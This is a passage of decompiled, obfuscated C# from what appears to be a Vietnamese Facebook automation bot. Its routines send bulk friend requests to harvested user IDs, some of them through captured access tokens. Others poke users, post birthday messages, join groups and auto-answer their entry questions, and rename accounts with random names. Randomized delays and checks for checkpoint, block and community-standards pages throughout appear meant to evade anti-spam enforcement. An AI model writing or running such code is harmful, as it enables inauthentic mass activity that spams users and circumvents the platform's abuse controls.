						D6AECB1B(int_3, D8B94DBC + GClass18.EB2AF72C("Đang") + $" {string_2} ({num5}/{num7}), đợi {{time}}s...", fCAC748E, e29F);
						if (flag5 && num4 == 1)
						{
							D212D133.method_14("https://mobile.facebook.com/" + (GClass6.A634CC94(text) ? ("profile.php?id=" + text) : text));
							D212D133.method_59();
							method_73(int_3, D8B94DBC, D212D133, D539E816);
						}
					}
				}
			}
			else
			{
				flag6 = true;
				D212D133.method_48();
				D212D133.B33FF529();
				do
				{
					switch (num3)
					{
					case 4:
						D212D133.method_14("https://www.facebook.com/messages/requests");
						break;
					case 5:
						D212D133.method_14("https://www.facebook.com/messages/t");
						break;
					case 3:
						D212D133.method_14("https://www.facebook.com/messages/filtered");
						break;
					}
					num6 = D212D133.method_122();
				}
				while (num6 == 1);
				if (new List<int> { -3, -2, -1, 2 }.Contains(num6))
				{
					return -1;
				}
				int num11 = 0;
				for (int num12 = 0; num12 < num7 + 10; num12++)
				{
					string text3 = "";
					if (num3 == 3 || num3 == 4)
					{
						text3 = "[aria-label=\"Requests\" i] .html-div:has([role=\"row\"]>[role=\"gridcell\"])|" + num11;
					}
					else if (num3 == 5)
					{
						text3 = "[aria-label=\"Chats\" i] .html-div:has([role=\"row\"]>[role=\"gridcell\"])|" + num12;
					}
					if (!D212D133.method_28(text3, (num12 == 0) ? 10 : 0))
					{
						break;
					}
					method_123(int_3, D8B94DBC + GClass18.EB2AF72C("Đang") + $" {string_2} ({num5 + 1}/{num7})...");
					D212D133.method_19(text3);
					D212D133.method_40(2.0);
					string text4 = D212D133.method_9(text3 + "|[aria-current=\"page\"]", "href");
					List<string> list4 = new List<string>();
					if (flag3)
					{
						int num13 = E638E032.random_0.Next(minValue2, num2 + 1);
						for (int j = 0; j < num13; j++)
						{
							if (list.Count == 0)
							{
								list = EAB8FD20(bC0244B);
							}
							string item2 = list[E638E032.random_0.Next(0, list.Count)];
							list.Remove(item2);
							list4.Add(item2);
						}
					}
					string text5 = "";
					if (flag)
					{
						lock (DF31C313)
						{
							if (DF31C313[string_3].Count != 0)
							{
								goto IL_07e0;
							}
							if (flag2)
							{
								break;
							}
							DF31C313[string_3] = EAB8FD20(dictionary_9[string_3]);
							goto IL_07e0;
							IL_07e0:
							text5 = DF31C313[string_3][0];
							DF31C313[string_3].Remove(text5);
							goto IL_0818;
						}
					}
					goto IL_0818;
					IL_0818:
					bool flag7;
					if ((flag7 = D212D133.D2AD1C91(text5, string.Join("|", list4))) && text4 == D212D133.method_9(text3 + "|[aria-current=\"page\"]", "href"))
					{
						flag7 = false;
					}
					if (flag7)
					{
						num5++;
						D6AECB1B(int_3, D8B94DBC + GClass18.EB2AF72C("Đang") + $" {string_2} ({num5}/{num7}), đợi {{time}}s...", fCAC748E, e29F);
						if (num5 >= num7)
						{
							break;
						}
					}
					else if (num3 == 3 || num3 == 4)
					{
						num11++;
					}
				}
			}
		}
		catch
		{
			num5 = -1;
		}
		if (flag6)
		{
			D212D133.method_49();
		}
		return num5;
	}

	private int method_98(ref string string_2, int DD98882C, string DD2482B8, A00DA00E a00DA00E_0, GClass8 DD0C6010, string A3AC1F30, string string_3)
	{
		method_132(DD98882C, "cId");
		List<string> source = new List<string>();
		List<string> list = new List<string>();
		List<string> source2 = new List<string>();
		int num = DD0C6010.method_4("typeDatTen");
		int num2 = DD0C6010.method_4("typeTenTuDat");
		if (num == 1)
		{
			if (num2 == 0)
			{
				source = DD0C6010.method_3("lstHo");
				list = DD0C6010.method_3("lstTenDem");
				source2 = DD0C6010.method_3("lstTen");
			}
		}
		else if (DD0C6010.method_4("typeTenRandom") == 0)
		{
			source = Class21.smethod_2();
			list = Class21.smethod_3();
			source2 = Class21.smethod_4();
		}
		else
		{
			source = Class21.B38DEB0F();
			list = new List<string>();
			source2 = Class21.smethod_5();
		}
		string text = "";
		string text2 = "";
		string text3 = "";
		string text4 = "";
		if (num == 1 && num2 == 1)
		{
			text4 = CE126100(ref dictionary_23, dictionary_24, string_3, DD0C6010.method_5("ckbTuDongXoaNoiDung"));
			string[] array = text4.Split(' ');
			text = array[0];
			text3 = array[array.Length - 1];
			if (array.Length > 2)
			{
				text2 = array[1];
			}
		}
		else
		{
			text = source.OrderBy((string string_0) => Guid.NewGuid()).First();
			if (list.Count > 0)
			{
				text2 = list.OrderBy((string string_0) => Guid.NewGuid()).First().Trim();
			}
			text3 = source2.OrderBy((string string_0) => Guid.NewGuid()).First();
			text4 = text + ((text2 == "") ? " " : (" " + text2 + " ")) + text3;
		}
		string text5 = DD2482B8 + GClass18.EB2AF72C("Đang") + " " + A3AC1F30 + ": ";
		method_123(DD98882C, text5 + GClass18.EB2AF72C("Đang chạy..."));
		if (GClass6.smethod_80(text4))
		{
			string_2 = (a00DA00E_0.method_97(text4) ? "Success" : "Fail");
		}
		else
		{
			string_2 = (a00DA00E_0.method_145(text, text2, text3).method_5("success") ? "Success" : "Fail");
		}
		return 1;
	}

	public int method_99(int int_3, string C59ECFB5, A00DA00E a00DA00E_0, GClass8 C19475B2, string string_2 = "")
	{
		int bA38C = C19475B2.method_4("nudSoLuongFrom");
		int f6183B = C19475B2.method_4("nudSoLuongTo");
		int fCAC748E = C19475B2.method_4("nudDelayFrom");
		int e29F = C19475B2.method_4("nudDelayTo");
		int num = 0;
		a00DA00E_0.method_48();
		try
		{
			int num2 = a00DA00E_0.D9AD2D17(bA38C, f6183B);
			int num3;
			do
			{
				a00DA00E_0.method_14("https://www.facebook.com/pokes/?locale=en_US");
				a00DA00E_0.method_40(2.0);
				num3 = a00DA00E_0.method_122();
			}
			while (num3 == 1);
			if (new List<int> { -3, -2, -1, 2 }.Contains(num3))
			{
				return -1;
			}
			int tickCount = Environment.TickCount;
			int num4 = 60;
			while (!E638E032.smethod_3() && Environment.TickCount - tickCount < num4 * 1000 && !a00DA00E_0.method_3())
			{
				string text = a00DA00E_0.D817272A(5.0, new List<string> { "//*[contains(@aria-label, \"Poke\") and not(contains(@aria-label, \"Poked\"))]", "//*[translate(text(), \"ABCDEFGHIJKLMNOPQRSTUVWXYZ\", \"abcdefghijklmnopqrstuvwxyz\")=\"no results\"]" });
				if (!(text == "") && !(text == "//*[translate(text(), \"ABCDEFGHIJKLMNOPQRSTUVWXYZ\", \"abcdefghijklmnopqrstuvwxyz\")=\"no results\"]"))
				{
					a00DA00E_0.method_19(text);
					num++;
					D6AECB1B(int_3, C59ECFB5 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num}/{num2}), delay {{time}}s...", fCAC748E, e29F);
					if (num < num2)
					{
						tickCount = Environment.TickCount;
						continue;
					}
					break;
				}
				break;
			}
		}
		catch
		{
		}
		a00DA00E_0.method_49();
		return 1;
	}

	public int method_100(int int_3, string string_2, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_3 = "")
	{
		int bA38C = gclass8_0.method_4("nudSoLuongFrom");
		int f6183B = gclass8_0.method_4("nudSoLuongTo");
		int fCAC748E = gclass8_0.method_4("nudDelayFrom");
		int e29F = gclass8_0.method_4("nudDelayTo");
		int num = 0;
		a00DA00E_0.method_48();
		try
		{
			int num2 = a00DA00E_0.D9AD2D17(bA38C, f6183B);
			int num3;
			do
			{
				a00DA00E_0.method_14("https://www.facebook.com/events/birthdays/?locale=en_US");
				a00DA00E_0.method_40(2.0);
				num3 = a00DA00E_0.method_122();
			}
			while (num3 == 1);
			if (new List<int> { -3, -2, -1, 2 }.Contains(num3))
			{
				return -1;
			}
			int tickCount = Environment.TickCount;
			int num4 = 60;
			while (!E638E032.smethod_3() && Environment.TickCount - tickCount < num4 * 1000 && !a00DA00E_0.method_3() && a00DA00E_0.method_28("[role=\"main\"] [role=\"textbox\"]", 5.0))
			{
				a00DA00E_0.method_20("[role=\"main\"] [role=\"textbox\"]");
				a00DA00E_0.method_23("[role=\"main\"] [role=\"textbox\"]");
				a00DA00E_0.method_40(2.0);
				if (a00DA00E_0.D38FD12D("[role=\"main\"] [method=\"POST\"] [aria-label=\"Loading...\"][role=\"status\"]", 60))
				{
					num++;
					D6AECB1B(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num}/{num2}), delay {{time}}s...", fCAC748E, e29F);
					if (num >= num2)
					{
						return 1;
					}
					tickCount = Environment.TickCount;
				}
			}
		}
		catch
		{
		}
		a00DA00E_0.method_49();
		return 1;
	}

	public int FB1D8A0F(int int_3, string string_2, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_3, string E99A23B2)
	{
		int minValue = gclass8_0.method_4("nudSoLuongFrom");
		int num = gclass8_0.method_4("nudSoLuongTo");
		int num2 = gclass8_0.method_4("nudDelayFrom");
		int num3 = gclass8_0.method_4("nudDelayTo");
		bool flag = gclass8_0.method_5("ckbTuongTac");
		gclass8_0.method_4("nudSoLuongBaiVietFrom");
		gclass8_0.method_4("nudSoLuongBaiVietTo");
		gclass8_0.method_5("ckbTuongTacLike");
		gclass8_0.method_5("ckbTuongTacComment");
		List<string> list = gclass8_0.method_3("txtComment");
		bool flag2 = gclass8_0.method_5("ckbTuDongXoaUid");
		bool flag3 = gclass8_0.method_5("ckbAddFriendApi");
		bool flag4 = false;
		int num4 = gclass8_0.method_4("nudTimesWarning", 5);
		int num5 = 0;
		int num6 = gclass8_0.method_4("cbbFacebookWeb");
		int num7 = 0;
		string text = "";
		if (list != null)
		{
			list = GClass6.smethod_31(list);
		}
		List<string> list2 = new List<string>();
		if (!flag2)
		{
			list2 = EAB8FD20(A012D435[E99A23B2]);
		}
		try
		{
			if (!flag3 || (a00DA00E_0.BBABFCAB.StartsWith("EAAAAU") && ADBF772A.smethod_7(a00DA00E_0.String_5, a00DA00E_0.BBABFCAB, a00DA00E_0.EE932202(), a00DA00E_0.String_9, a00DA00E_0.Int32_1)))
			{
				goto IL_018a;
			}
			a00DA00E_0.BBABFCAB = a00DA00E_0.D0A80490();
			if (!(a00DA00E_0.BBABFCAB == ""))
			{
				A5325FBA(int_3, "cToken", a00DA00E_0.BBABFCAB, "token");
				goto IL_018a;
			}
			goto end_IL_010e;
			IL_018a:
			int num8 = E638E032.random_0.Next(minValue, num + 1);
			while (num7 < num8 && !E638E032.smethod_3())
			{
				if (flag4 || (E99A23B2 != "" && !flag2))
				{
					if (list2.Count != 0)
					{
						text = list2[E638E032.random_0.Next(0, list2.Count)];
						list2.Remove(text);
						goto IL_0285;
					}
					break;
				}
				lock (A012D435)
				{
					if (A012D435[E99A23B2].Count == 0)
					{
						break;
					}
					text = A012D435[E99A23B2][E638E032.random_0.Next(0, A012D435[E99A23B2].Count)];
					A012D435[E99A23B2].Remove(text);
					goto IL_0285;
				}
				IL_0285:
				if (flag3)
				{
					try
					{
						switch (GClass6.A6980434($"AddFriendByToken('{a00DA00E_0.BBABFCAB}','{text}','{a00DA00E_0.String_9}',{a00DA00E_0.Int32_1})"))
						{
						default:
							num5++;
							if (num5 >= num4)
							{
								break;
							}
							continue;
						case "checkpoint":
							break;
						case "fb_blocked":
							a00DA00E_0.Boolean_6 = true;
							break;
						case "true":
							num7++;
							if (num7 >= num8)
							{
								break;
							}
							D6AECB1B(int_3, string_2 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_3, num7, num8, GClass18.EB2AF72C("đợi")), num2, num3);
							num5 = 0;
							continue;
						}
					}
					catch
					{
						continue;
					}
					break;
				}
				while (true)
				{
					if (num6 != 0)
					{
						a00DA00E_0.method_14("https://facebook.com/" + (GClass6.A634CC94(text) ? ("profile.php?id=" + text) : text));
					}
					else
					{
						a00DA00E_0.method_14("https://mobile.facebook.com/" + (GClass6.A634CC94(text) ? ("profile.php?id=" + text) : text));
					}
					if (!a00DA00E_0.method_94())
					{
						int num9 = a00DA00E_0.method_122();
						if (num9 == 1)
						{
							continue;
						}
						if (!new List<int> { -3, -2, -1, 2 }.Contains(num9))
						{
							switch (a00DA00E_0.C3250D05())
							{
							case 1:
							{
								a00DA00E_0.method_13();
								if (a00DA00E_0.B33FF529() != 2)
								{
									continue;
								}
								string text4 = "[aria-label^=\"Add \"]";
								if (!a00DA00E_0.method_28(text4))
								{
									num9 = a00DA00E_0.method_122();
									if (num9 == 1)
									{
										continue;
									}
									if (new List<int> { -3, -2, -1, 2 }.Contains(num9))
									{
										return -1;
									}
									break;
								}
								if (flag)
								{
									method_73(int_3, string_2, a00DA00E_0, gclass8_0);
									if (num6 == 0)
									{
										a00DA00E_0.method_14("https://mobile.facebook.com/" + (GClass6.A634CC94(text) ? ("profile.php?id=" + text) : text));
										a00DA00E_0.method_59();
									}
									else
									{
										a00DA00E_0.method_14("https://facebook.com/" + (GClass6.A634CC94(text) ? ("profile.php?id=" + text) : text));
									}
								}
								a00DA00E_0.method_30(text4);
								a00DA00E_0.method_41(2, 3);
								a00DA00E_0.F51C9FAA(text4);
								a00DA00E_0.method_41(1, 2);
								num5 = (a00DA00E_0.method_115() ? (num5 + 1) : 0);
								if (num5 < num4)
								{
									num7++;
									method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num7}/{num8})...");
									if (a00DA00E_0.method_3())
									{
										return -2;
									}
									string text5 = a00DA00E_0.method_5();
									if (!text5.Contains("help/contact/571927962827151") && !text5.Contains("/communitystandards"))
									{
										if (num7 < num8)
										{
											method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_3, num7, num8, GClass18.EB2AF72C("đợi")), E638E032.random_0.Next(num2, num3 + 1));
											break;
										}
									}
									else
									{
										a00DA00E_0.Boolean_6 = true;
									}
								}
								goto end_IL_010e;
							}
							case 2:
							{
								string text2 = a00DA00E_0.D817272A(5.0, new List<string> { "a[href*=\"friends/profile_add_friend\"]", "a[href*=\"friends/profile/add\"]" });
								if (!(text2 != ""))
								{
									num9 = a00DA00E_0.method_122();
									if (num9 == 1)
									{
										continue;
									}
									if (new List<int> { -3, -2, -1, 2 }.Contains(num9))
									{
										return -1;
									}
									break;
								}
								bool flag5 = false;
								try
								{
									flag5 = !Convert.ToBoolean(a00DA00E_0.method_16("var x=document.querySelector('[data-sigil=\"add-friend hq-profile-logging-action-bar-button\"]').getAttribute('style')+''; return x.includes('display:none')+''").ToString());
								}
								catch
								{
								}
								if (!flag5)
								{
									break;
								}
								if (flag)
								{
									method_73(int_3, string_2, a00DA00E_0, gclass8_0);
									if (num6 == 0)
									{
										a00DA00E_0.method_14("https://mobile.facebook.com/" + (GClass6.A634CC94(text) ? ("profile.php?id=" + text) : text));
										a00DA00E_0.method_59();
									}
									else
									{
										a00DA00E_0.method_14("https://facebook.com/" + (GClass6.A634CC94(text) ? ("profile.php?id=" + text) : text));
									}
								}
								a00DA00E_0.method_20(text2);
								a00DA00E_0.F51C9FAA(text2);
								a00DA00E_0.method_41(1, 2);
								num5 = (a00DA00E_0.method_115() ? (num5 + 1) : 0);
								if (num5 < num4)
								{
									num7++;
									method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num7}/{num8})...");
									if (a00DA00E_0.method_3())
									{
										return -2;
									}
									string text3 = a00DA00E_0.method_5();
									if (!text3.Contains("help/contact/571927962827151"))
									{
										if (num7 < num8)
										{
											D6AECB1B(int_3, string_2 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_3, num7, num8, GClass18.EB2AF72C("đợi")), num2, num3);
											break;
										}
									}
									else
									{
										a00DA00E_0.Boolean_6 = true;
									}
								}
								goto end_IL_010e;
							}
							}
							break;
						}
						return -1;
					}
					return -4;
				}
			}
			end_IL_010e:;
		}
		catch (Exception ex)
		{
			GClass6.smethod_57(null, ex.ToString());
			num7 = -1;
		}
		return num7;
	}

	public int method_101(int AD17901E, string string_2, A00DA00E a00DA00E_0, int int_3, int BC1BEA89, int F097F682, int ED0AE09A, string string_3)
	{
		int num = 0;
		try
		{
			int num2 = 0;
			int num3 = 5;
			int num4 = 0;
			int num5 = E638E032.random_0.Next(int_3, BC1BEA89 + 1);
			List<string> list = new List<string>();
			GClass7.smethod_3(a00DA00E_0);
			a00DA00E_0.method_41(2, 3);
			if (a00DA00E_0.method_28("[data-sigil=\"mufi-inline\"]>div:nth-child(1) a", 10.0))
			{
				while (num < num5)
				{
					while (true)
					{
						int item = a00DA00E_0.method_122();
						if (!new List<int> { -3, -2, -1, 2 }.Contains(item))
						{
							if (!a00DA00E_0.DC108C3D("[data-store*=\"linkdata\"]>div>header>div:nth-child(2)>div>div>div>div>a|" + num4 * 2))
							{
								break;
							}
							a00DA00E_0.method_40(1.0);
							string text = a00DA00E_0.method_16("return document.querySelectorAll('[data-store*=\"linkdata\"]>div>header>div:nth-child(2)>div>div>div>div>a')[" + num4 * 2 + "].href").ToString();
							if (text == "https://m.facebook.com/home.php#")
							{
								text = a00DA00E_0.method_16("return document.querySelectorAll('[data-store*=\"linkdata\"]>div>header>div:nth-child(2)>div>div>div>div>a')[" + (num4 * 2 + 1) + "].href").ToString();
							}
							string value = Regex.Match(text, "fbid=(.*?)&").Groups[1].Value;
							if (value == "")
							{
								value = Regex.Match(text, "permalink/(.*?)/").Groups[1].Value;
							}
							if (!list.Contains(value))
							{
								list.Add(value);
								a00DA00E_0.F51C9FAA("[data-sigil=\"m-feed-voice-subtitle\"] a|" + num4);
								a00DA00E_0.method_41(2, 3);
								if (a00DA00E_0.method_28("[data-sigil=\"m-mentions-expand\"]>div>div:nth-child(2) span", 10.0))
								{
									a00DA00E_0.F51C9FAA("[data-sigil=\"m-mentions-expand\"] a");
									a00DA00E_0.method_41(2, 3);
									if (a00DA00E_0.method_28("[data-sigil=\"m-add-friend-flyout\"] button", 10.0))
									{
										int num6 = Convert.ToInt32(a00DA00E_0.method_16("return document.querySelectorAll('[data-sigil=\"touchable m-add-friend\"] button').length").ToString());
										int num7 = 0;
										while (num7 < num6)
										{
											if (num != num5)
											{
												item = a00DA00E_0.method_122();
												if (new List<int> { -3, -2, -1, 2 }.Contains(item))
												{
													return -1;
												}
												a00DA00E_0.method_19("[data-sigil=\"touchable m-add-friend\"] button|" + num7);
												a00DA00E_0.method_40(1.0);
												num2 = (a00DA00E_0.method_115() ? (num2 + 1) : 0);
												if (num2 < num3)
												{
													num++;
													method_123(AD17901E, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3}({num}/{num5})...");
													a00DA00E_0.method_40(E638E032.random_0.Next(F097F682, ED0AE09A + 1));
													num7++;
													continue;
												}
											}
											goto end_IL_0002;
										}
									}
									a00DA00E_0.method_15(2);
									a00DA00E_0.method_41(2, 3);
									num4++;
									goto IL_0304;
								}
								num4++;
								a00DA00E_0.method_15();
							}
							else
							{
								num4++;
							}
							continue;
						}
						return -1;
					}
					break;
					IL_0304:;
				}
			}
			end_IL_0002:;
		}
		catch
		{
		}
		return num;
	}

	public int D81BF72F(int CA0E30A5, string F4306BA3, A00DA00E BF17ED95, GClass8 gclass8_0, string string_2, string string_3)
	{
		int minValue = gclass8_0.method_4("nudSoLuongFrom");
		int num = gclass8_0.method_4("nudSoLuongTo");
		int fCAC748E = gclass8_0.method_4("nudDelayFrom");
		int e29F = gclass8_0.method_4("nudDelayTo");
		bool flag = gclass8_0.method_5("ckbTuDongXoaUid");
		List<string> list = null;
		list = ((!gclass8_0.method_2("txtUid")) ? BF17ED95.method_52() : gclass8_0.method_3("txtUid"));
		int num2 = 0;
		int num3 = E638E032.random_0.Next(minValue, num + 1);
		string text = "";
		bool flag2 = false;
		try
		{
			int num4 = 0;
			int num5 = 5;
			while (list.Count > 0)
			{
				if (flag)
				{
					lock (dictionary_18)
					{
						if (dictionary_18[string_3].Count == 0)
						{
							break;
						}
						text = dictionary_18[string_3].smethod_7();
						dictionary_18[string_3].Remove(text);
						goto IL_019f;
					}
				}
				text = list[E638E032.random_0.Next(0, list.Count)];
				list.Remove(text);
				goto IL_019f;
				IL_019f:
				while (true)
				{
					BF17ED95.method_14("https://m.facebook.com/" + text + "/friends");
					int num6 = BF17ED95.method_122();
					if (num6 != 1)
					{
						if (new List<int> { -3, -2, -1, 2 }.Contains(num6))
						{
							return -1;
						}
						int num7 = BF17ED95.C3250D05();
						if (num7 != 1 || flag2)
						{
							break;
						}
						flag2 = true;
						BF17ED95.method_48();
						if (BF17ED95.B33FF529() != 1)
						{
							BF17ED95.method_54();
							break;
						}
					}
				}
				string text2 = "[aria-label=\"Add friend\" i],[data-sigil=\"m-add-friend-flyout\"]:not([style*=\"display: none\"]) [data-sigil~=\"m-add-friend\"]>button";
				while (BF17ED95.method_28(text2))
				{
					num4 = (BF17ED95.method_115() ? (num4 + 1) : 0);
					if (num4 < num5)
					{
						if (!BF17ED95.method_19(text2))
						{
							goto IL_026b;
						}
						num2++;
						if (num2 < num3)
						{
							D6AECB1B(CA0E30A5, F4306BA3 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_2, num2, num3, GClass18.EB2AF72C("đợi")), fCAC748E, e29F);
							goto IL_026b;
						}
					}
					goto end_IL_008f;
					IL_026b:
					if (BF17ED95.method_3())
					{
						break;
					}
				}
			}
			end_IL_008f:;
		}
		catch
		{
			num2 = -1;
		}
		if (flag2)
		{
			BF17ED95.method_49();
		}
		return num2;
	}

	public int method_102(int int_3, string string_2, A00DA00E a00DA00E_0, GClass8 F8B2D330, string string_3 = "", string string_4 = "")
	{
		int bA38C = F8B2D330.method_4("nudSoLuongFrom");
		int f6183B = F8B2D330.method_4("nudSoLuongTo");
		int fCAC748E = F8B2D330.method_4("nudDelayFrom");
		int e29F = F8B2D330.method_4("nudDelayTo");
		bool flag = F8B2D330.method_5("ckbTuDongTraLoiCauHoi");
		List<string> list = F8B2D330.method_3("txtCauTraLoi");
		int num = F8B2D330.method_4("cbbCauTraLoi");
		bool flag2 = F8B2D330.method_5("ckbTuDongXoaUid");
		bool flag3 = F8B2D330.method_5("ckbUuTienMbasic");
		int num2 = 0;
		List<string> list2 = new List<string>();
		if (!flag2)
		{
			list2 = EAB8FD20(dictionary_0[string_4]);
		}
		bool flag4 = false;
		try
		{
			int num3 = a00DA00E_0.D9AD2D17(bA38C, f6183B);
			string text = "";
			int num4 = 0;
			while (num4 < num3)
			{
				if (string_4 != "" && !flag2)
				{
					if (list2.Count != 0)
					{
						text = list2.smethod_7();
						list2.Remove(text);
						goto IL_0168;
					}
					break;
				}
				lock (dictionary_0)
				{
					if (dictionary_0[string_4].Count == 0)
					{
						break;
					}
					text = dictionary_0[string_4].smethod_7();
					dictionary_0[string_4].Remove(text);
					goto IL_0168;
				}
				IL_0168:
				method_123(int_3, string_2 + $"Đang {string_3} ({num2 + 1}/{num3})...");
				bool flag5 = false;
				while (true)
				{
					a00DA00E_0.method_14(a00DA00E_0.DA29D8AA(text, ((!flag3) ? "https://facebook.com" : "https://mbasic.facebook.com") + "/groups"));
					a00DA00E_0.method_40(2.0);
					int num5 = a00DA00E_0.method_122();
					if (num5 == 1)
					{
						continue;
					}
					if (!new List<int> { -3, -2, -1, 2 }.Contains(num5))
					{
						if (a00DA00E_0.method_94())
						{
							break;
						}
						if (!a00DA00E_0.method_28("[href$=\"facebook.com/help\"]"))
						{
							int num6 = a00DA00E_0.C3250D05();
							if (num6 == 1 && !flag4)
							{
								flag4 = true;
								a00DA00E_0.method_48();
								if (a00DA00E_0.B33FF529() == 1)
								{
									continue;
								}
								a00DA00E_0.method_54();
							}
							if (num6 == 1 || num6 == 3)
							{
								if (num == 0)
								{
									list = AF9ED70D.smethod_0(list);
								}
								string text2 = a00DA00E_0.F8938E06(flag, list);
								if (a00DA00E_0.Boolean_6)
								{
									break;
								}
								flag5 = text2 == "success" || text2 == "pending";
							}
							else
							{
								a00DA00E_0.F13AE93C(500);
								for (int i = 0; i < 5; i++)
								{
									string text3 = a00DA00E_0.D817272A(0.0, new List<string> { "[href*=\"/groups/members/search/?group_id=\"]", "[use=\"special\"]", "[use=\"normal\"]" });
									if (!(text3 == "[href*=\"/groups/members/search/?group_id=\"]") && !(text3 == "[use=\"normal\"]"))
									{
										if (!(text3 == "[use=\"special\"]"))
										{
											if (!a00DA00E_0.F51C9FAA("a[data-ajaxify-href*=\"invite_response=accept\"]"))
											{
												a00DA00E_0.method_40(1.0);
												continue;
											}
											a00DA00E_0.method_40(3.0);
											flag5 = true;
											break;
										}
										a00DA00E_0.F51C9FAA("[use=\"special\"]");
										a00DA00E_0.method_40(3.0);
										if (flag && list.Count > 0)
										{
											A29892A2(a00DA00E_0, list, num);
										}
										flag5 = true;
										break;
									}
									flag5 = true;
									break;
								}
							}
							if (flag5)
							{
								num2++;
								if (num2 >= num3)
								{
									break;
								}
								D6AECB1B(int_3, string_2 + $"Đang {string_3} ({num2}/{num3}), đơ\u0323i {{time}}s...", fCAC748E, e29F);
								if (a00DA00E_0.method_3())
								{
									return -2;
								}
							}
						}
						num4++;
						goto IL_041e;
					}
					return -1;
				}
				break;
				IL_041e:;
			}
		}
		catch
		{
			num2 = -1;
		}
		if (flag4)
		{
			a00DA00E_0.method_49();
		}
		return num2;
	}

	public int method_103(A00DA00E a00DA00E_0, string C63FAC16, bool D31B79BD, List<string> FCBA021D)
	{
		int num;
		do
		{
			a00DA00E_0.method_14("https://www.facebook.com/" + C63FAC16);
			a00DA00E_0.method_40(2.0);
			a00DA00E_0.method_54();
			num = a00DA00E_0.method_122();
		}
		while (num == 1);
		if (new List<int> { -3, -2, -1, 2 }.Contains(num))
		{
			return -1;
		}
		bool flag = true;
		string text = "[aria-label=\"Join Group\"],[aria-label=\"Join group\"],[aria-label=\"Follow Group\"],[aria-label=\"Follow group\"]";
		string text2 = a00DA00E_0.D817272A(10.0, new List<string> { "[aria-label=\"Cancel Request\"]", "[aria-label=\"Invite\"]", text });
		if (text2 == text)
		{
			int num2 = a00DA00E_0.F9AC8B01(text);
			for (int i = 0; i < num2; i++)
			{
				if (a00DA00E_0.F51C9FAA(text + "|" + i))
				{
					break;
				}
			}
		}
		else
		{
			string string_ = "[role=\"feed\"] form [role=\"textbox\"]";
			if (!a00DA00E_0.method_28(string_))
			{
				flag = false;
			}
		}
		if (flag)
		{
			a00DA00E_0.method_40(5.0);
			a00DA00E_0.D38FD12D(text + " [role=\"progressbar\"]", 30);
			if (a00DA00E_0.method_28("[aria-label=\"Done\"]"))
			{
				a00DA00E_0.method_16("document.querySelectorAll('[aria-label=\"Done\"]').forEach(e=>e.click())");
			}
			text2 = a00DA00E_0.D817272A(10.0, new List<string> { "[aria-label^=\"Participa\"][role=\"dialog\"],[aria-label=\"Answer questions\"][role=\"dialog\"]", "[aria-label=\"Messenger\"]", "[aria-label=\"Cancel Request\"]" });
			if (text2 == "[aria-label^=\"Participa\"][role=\"dialog\"],[aria-label=\"Answer questions\"][role=\"dialog\"]")
			{
				if (D31B79BD)
				{
					method_104(a00DA00E_0, text2, FCBA021D);
				}
				else
				{
					a00DA00E_0.F51C9FAA("[role=\"dialog\"] [role=\"button\"]");
					a00DA00E_0.method_40(2.0);
					a00DA00E_0.F51C9FAA("[role=\"dialog\"] [role=\"button\"]");
					a00DA00E_0.method_40(1.0);
				}
			}
		}
		return 1;
	}

	private void method_104(A00DA00E FE01D13A, string string_2, List<string> FFB2C09F)
	{
		List<string> list = new List<string>();
		string text = "";
		string text2 = string_2 + " textarea";
		int num = FE01D13A.F9AC8B01(text2);
		for (int i = 0; i < num; i++)
		{
			if (list.Count == 0)
			{
				list = GClass6.FF1E10BB(FFB2C09F);
			}
			text = list.OrderBy((string D780BCAB) => Guid.NewGuid()).First();
			text = GClass6.C61F4EB9(text);
			list.Remove(text);
			FE01D13A.A38B3714(text2 + "|" + i, text);
			FE01D13A.method_40(1.0);
		}
		string text3 = string_2 + " input[type=\"checkbox\"][aria-checked=\"false\"]";
		int num2 = FE01D13A.F9AC8B01(text3);
		for (int j = 0; j < num2; j++)
		{
			FE01D13A.F51C9FAA(text3 + "|" + j);
			FE01D13A.method_40(1.0);
		}
		string text4 = string_2 + " input[type=\"radio\"][aria-checked=\"false\"]";
		int num3 = FE01D13A.F9AC8B01(text4);
		for (int k = 0; k < num3; k++)
		{
			FE01D13A.F51C9FAA(text4 + "|" + k);
			FE01D13A.method_40(1.0);
		}
		string text5 = string_2 + " [aria-label=\"Submit\"]";
		int num4 = FE01D13A.F9AC8B01(text5);
		for (int l = 0; l < num4; l++)
		{
			FE01D13A.F51C9FAA(text5 + "|" + l);
			FE01D13A.method_40(1.0);
		}
	}

	private void A29892A2(A00DA00E a00DA00E_0, List<string> list_5, int A89DD8AB)
	{
		List<string> list = EAB8FD20(list_5);
		int num = Convert.ToInt32(a00DA00E_0.method_16("return document.querySelectorAll('textarea').length").ToString());
		if (num > 0)
		{
			for (int i = 2; i < num + 2; i++)
			{
				if (list.Count == 0)
				{
					list = EAB8FD20(list_5);
				}
				string text = "";
				text = ((A89DD8AB != 0) ? list.First() : list.smethod_7());
				list.Remove(text);
				a00DA00E_0.D4AB1315("#root > div > div > div:nth-child(2) > div:nth-child(" + i + ") > div > textarea", text);
				a00DA00E_0.method_40(2.0);
			}
		}
		a00DA00E_0.F51C9FAA("[use=\"primary\"]");
		a00DA00E_0.method_40(2.0);
		a00DA00E_0.F49F5326();
	}

	private void method_105(string string_2)
	{
		Invoke((MethodInvoker)delegate
		{
			try
			{
				if (string_2 == "start")
				{
					plQuanLyThuMuc.Enabled = false;
					D4A7DE86.Image = D5394895;
					D4A7DE86.Text = GClass18.EB2AF72C("Dừng Tương Tác");
					GClass22.AB214B09(E2353C8F, bool_0: false);
				}
				else if (string_2 == "stop")
				{
					D4A7DE86.Text = GClass18.EB2AF72C("Chạy Tương Tác");
					plQuanLyThuMuc.Enabled = true;
					D4A7DE86.Image = F52F8427;
					D4A7DE86.Enabled = true;
